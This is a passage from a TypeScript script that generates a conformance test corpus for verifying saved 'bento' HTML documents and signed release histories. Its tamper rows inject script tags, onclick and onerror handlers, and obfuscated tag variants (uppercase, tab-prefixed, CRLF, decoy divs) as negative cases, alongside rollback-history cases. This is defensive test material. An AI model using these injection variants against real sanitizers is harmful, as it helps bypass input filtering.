  { name: 'genuine-save-length-changing-text', html: file(r1, { title: 'İstanbul ß', doc: '{"format":"bento/test","title":"İstanbul ı ß ﬃ"}', preview: '<p>İİİİ ﬃ</p>' }), ok: true, why: 'a genuine save in Turkish (and ß, ﬃ)' },
  // vault's 9
  { name: 'sec1-transient-script', html: at(save1, '</body>', `<${S} data-bento-transient>evil()</${S}></body>`), ok: false, why: 'a script under a stripped selector (§13)' },
  { name: 'sec2-extra-preview-script', html: at(save1, '</body>', `<${S} data-bento-preview>evil()</${S}></body>`), ok: false, why: 'a second remover-shaped script' },
  { name: 'sec3-loader-byte', html: at(save1, 'load1()', 'load1( )'), ok: false, why: 'one loader byte changed' },
  { name: 'sec4-plain-script', html: at(save1, '</body>', `<${S}>evil()</${S}></body>`), ok: false, why: 'a plain script' },
  { name: 'sec5-onclick', html: at(save1, '<body>', '<body onclick="x">'), ok: false, why: 'onclick on body' },
  { name: 'v1-doc-executable', html: at(save1, 'type="application/bento+json" id="bento-doc"', 'type="text/javascript" id="bento-doc"'), ok: false, why: 'the doc block retyped as executable' },
  { name: 'v2-script-in-preview', html: at(save1, 'data-bento-preview="1"><p>', `data-bento-preview="1"><${S}>evil()</${S}><p>`), ok: false, why: 'a script inside the preview markup' },
  { name: 'v3-onerror-in-preview', html: at(save1, '<p>Page one</p>', '<img src=x onerror="evil()">'), ok: false, why: 'onerror inside the preview markup' },
  { name: 'v4-second-doc-anchor', html: at(save1, '</body>', `<${S} id="bento-doc">evil()</${S}></body>`), ok: false, why: 'a second doc anchor' },
  // security's 7
  { name: 's1-script-after-html', html: save1 + `<${S}>evil()</${S}>`, ok: false, why: 'a trailing script after </html>' },
  { name: 's2-trailing-bytes', html: save1 + 'x', ok: false, why: 'trailing bytes' },
  { name: 's3-leading-bytes', html: 'x' + save1, ok: false, why: 'leading bytes before <!DOCTYPE' },
  { name: 's4-uppercase-preview-script', html: at(save1, '</body>', `<SCRIPT DATA-BENTO-PREVIEW>evil()</SCRIPT></body>`), ok: false, why: 'an uppercase <SCRIPT DATA-BENTO-PREVIEW>' },
  { name: 's5-decoy-preview-div', html: at(save1, '<div data-bento-preview="1">', `<div data-bento-preview="1"><${S}>evil()</${S}></div><div data-bento-preview="1">`), ok: false, why: 'an attacker preview div placed to shift the span' },
  { name: 's6-crlf', html: save1.replace(/\n/g, '\r\n'), ok: false, why: 'CRLF in the skeleton' },
  { name: 's7-tab-script', html: at(save1, '</body>', `<\t${S}>evil()</${S}></body>`), ok: false, why: '"<\\tscript>"' },
]
if (strict.filter((r) => !r.ok).length !== 16) throw new Error('the strict corpus must carry exactly the 16 tamper rows')

// --- history rows: anti-rollback (acceptHistory) ---------------------------------------
const without = (h: History, v: string): History => ({ ...h, releases: h.releases.filter((e) => e.version !== v) })
const older = without(history, '1.2.0')
const histories: Array<{ name: string; held: History | null; incoming: History; ok: boolean; why: string }> = [
  { name: 'first', held: null, incoming: history, ok: true, why: 'the first history a host sees' },
  { name: 'newer-superset', held: older, incoming: history, ok: true, why: 'a newer history keeping every held entry' },
  { name: 'same-again', held: history, incoming: history, ok: true, why: 'the same history again' },
  { name: 'replayed-older', held: history, incoming: older, ok: false, why: 'ROLLBACK: a replayed older history' },
  { name: 'lacks-held-entry', held: history, incoming: without(history, '1.0.0'), ok: false, why: 'ROLLBACK: it lacks an entry the host holds' },
  { name: 'changed-entry', held: history, incoming: { ...history, releases: history.releases.map((e) => (e.version === '1.0.0' ? { ...e, sha256: 'c'.repeat(64) } : e)) }, ok: false, why: 'an entry changed' },
  { name: 'other-app', held: null, incoming: { ...history, app: 'bento-other' }, ok: false, why: "another app's history" },
  { name: 'not-newest-first', held: null, incoming: { ...history, releases: [...history.releases].reverse() }, ok: false, why: 'malformed: not newest first' },
]

// --- the frozen REAL release (vault): bento.page's slides 1.2.10 shell and its signed
// history, copied once and never regenerated, so the corpus carries real bytes and
// the real history's shape. Its document block is empty: the published shell IS a
// fresh shell. The app is "bento-slides", not the directory's "slides".
const REAL = 'real/slides-1.2.10'
const realEnv = JSON.parse(readFileSync(join(OUT, REAL, 'history.json'), 'utf8'))
const realHistory: History = JSON.parse(realEnv.payload)
const realShell = readFileSync(join(OUT, REAL, 'Bento_Slides.bento.html'), 'utf8')
type Held = { name: string; case: string; html: string; held: Array<'synthetic' | 'real'>; verdict: 'genuine' | 'unknown'; app?: string; release?: string; why: string }
const held: Held[] = [
  { name: 'real-1.2.10-own-history', case: `${REAL}/Bento_Slides.bento.html`, html: realShell, held: ['real'], verdict: 'genuine', app: 'bento-slides', release: '1.2.10', why: 'the published 1.2.10 shell against its own published history' },
  { name: 'real-1.2.10-every-held', case: `${REAL}/Bento_Slides.bento.html`, html: realShell, held: ['synthetic', 'real'], verdict: 'genuine', app: 'bento-slides', release: '1.2.10', why: 'its document block is empty, so the host tries EVERY held history: exactly one matches' },
  { name: 'real-1.2.10-wrong-history', case: `${REAL}/Bento_Slides.bento.html`, html: realShell, held: ['synthetic'], verdict: 'unknown', why: 'only another app\'s history is held: nothing matches (the control: matching is not vacuous)' },
  { name: 'synthetic-every-held', case: 'served/genuine-1.0.0.html', html: g, held: ['real', 'synthetic'], verdict: 'genuine', app: 'bento-test', release: '1.0.0', why: 'a synthetic genuine file, with the real history held first' },
  { name: 'two-held-match', case: 'served/genuine-1.0.0.html', html: g, held: ['synthetic', 'synthetic'], verdict: 'unknown', why: 'two held histories match: ambiguous, never the first one found' },
  { name: 'synthetic-fresh-every-held', case: 'served/fresh-empty-doc.html', html: file(r1, { doc: '' }), held: ['real', 'synthetic'], verdict: 'genuine', app: 'bento-test', release: '1.0.0', why: 'a synthetic fresh shell names no app: found by trying every held history' },
]

// --- an ambiguous history: two entries with identical blocks (unsigned: it's about the
// matching rule, not the signature). A file matching both is UNKNOWN, never "the first".
const twins: History = { ...history, releases: [{ ...history.releases.find((e) => e.version === '1.0.0')!, version: '1.3.0' }, ...history.releases] }
const ambiguous = [{ name: 'twin-entries', history: twins, html: g, verdict: 'unknown' as const, why: 'two entries match every block: ambiguous' }]

// --- check the reference agrees with every declared verdict, then write -----------------
const disagree: string[] = []
for (const r of served) {
  const v = await verifyServed(r.html, history)
  const got = v.verdict === 'genuine' ? `genuine ${v.release.version}` : 'unknown'
  const want = r.verdict === 'genuine' ? `genuine ${r.release}` : 'unknown'
  if (got !== want) disagree.push(`served ${r.name}: declared ${want}, the reference says ${got}`)
}
for (const r of ambiguous) if ((await verifyServed(r.html, r.history)).verdict !== r.verdict) disagree.push(`ambiguous ${r.name}: declared ${r.verdict}`)
for (const r of held) {
  const v = await verifyServedHeld(r.html, r.held.map((n) => n === 'real' ? realHistory : history))
  if (v.verdict !== r.verdict || v.app !== r.app || (v.verdict === 'genuine' && v.release.version !== r.release)) disagree.push(`held ${r.name}: declared ${r.verdict} ${r.app ?? ''} ${r.release ?? ''}, got ${v.verdict} ${v.app ?? ''}`)
}
for (const r of strict) if (verifyStrict(r.html, expected).ok !== r.ok) disagree.push(`strict ${r.name}: declared ${r.ok ? 'pass' : 'refuse'}`)
for (const r of histories) if (acceptHistory(r.held, r.incoming, 'bento-test').ok !== r.ok) disagree.push(`history ${r.name}: declared ${r.ok ? 'accept' : 'refuse'}`)
if (disagree.length) { console.error(`the reference disagrees with the declared verdicts:\n  ${disagree.join('\n  ')}`); process.exit(1) }

const { privateKey, publicKey } = generateKeyPairSync('ec', { namedCurve: 'P-256' })
const payload = JSON.stringify(history)
const envelope = { payload, sig: sign('sha256', Buffer.from(payload, 'utf8'), { key: privateKey, dsaEncoding: 'ieee-p1363' }).toString('base64') }

// clear only what this generator owns: README.md is written by hand and stays
for (const d of ['served', 'strict']) rmSync(join(OUT, d), { recursive: true, force: true })
mkdirSync(join(OUT, 'served'), { recursive: true }); mkdirSync(join(OUT, 'strict'), { recursive: true })
for (const r of served) writeFileSync(join(OUT, 'served', `${r.name}.html`), r.html)
for (const r of strict) writeFileSync(join(OUT, 'strict', `${r.name}.html`), r.html)
writeFileSync(join(OUT, 'history.json'), JSON.stringify(envelope, null, 2) + '\n')
writeFileSync(join(OUT, 'test-public-key.json'), JSON.stringify(publicKey.export({ format: 'jwk' }), null, 2) + '\n')
writeFileSync(join(OUT, 'strict-expected.json'), JSON.stringify(expected, null, 2) + '\n')
writeFileSync(join(OUT, 'expected.json'), JSON.stringify({
  note: 'gate-1 conformance corpus (bento/connect K5). Every host must reach each verdict. Regenerate with node scripts/gen-gate1-corpus.ts; check with node scripts/test-gate1.ts.',
  app: 'bento-test',
  served: served.map((r) => ({ case: `served/${r.name}.html`, verdict: r.verdict, ...(r.release ? { release: r.release } : {}), why: r.why })),
  strict: strict.map((r) => ({ case: `strict/${r.name}.html`, ok: r.ok, why: r.why })),
  history: histories.map((r) => ({ name: r.name, held: r.held, incoming: r.incoming, ok: r.ok, why: r.why })),
  histories: { synthetic: { history: 'history.json', key: 'test-public-key.json' }, real: { history: `${REAL}/history.json`, key: `${REAL}/release-public-key.json` } },
  held: held.map((r) => ({ name: r.name, case: r.case, held: r.held, verdict: r.verdict, ...(r.app ? { app: r.app, release: r.release } : {}), why: r.why })),
  ambiguous: ambiguous.map((r) => { writeFileSync(join(OUT, 'served', `${r.name}.html`), r.html); return { case: `served/${r.name}.html`, history: r.history, verdict: r.verdict, why: r.why } }),
}, null, 2) + '\n')
console.log(`wrote ${OUT}: ${served.length} served rows, ${strict.length} strict rows (16 tampers), ${histories.length} history rows, ${held.length} held-histories rows`)
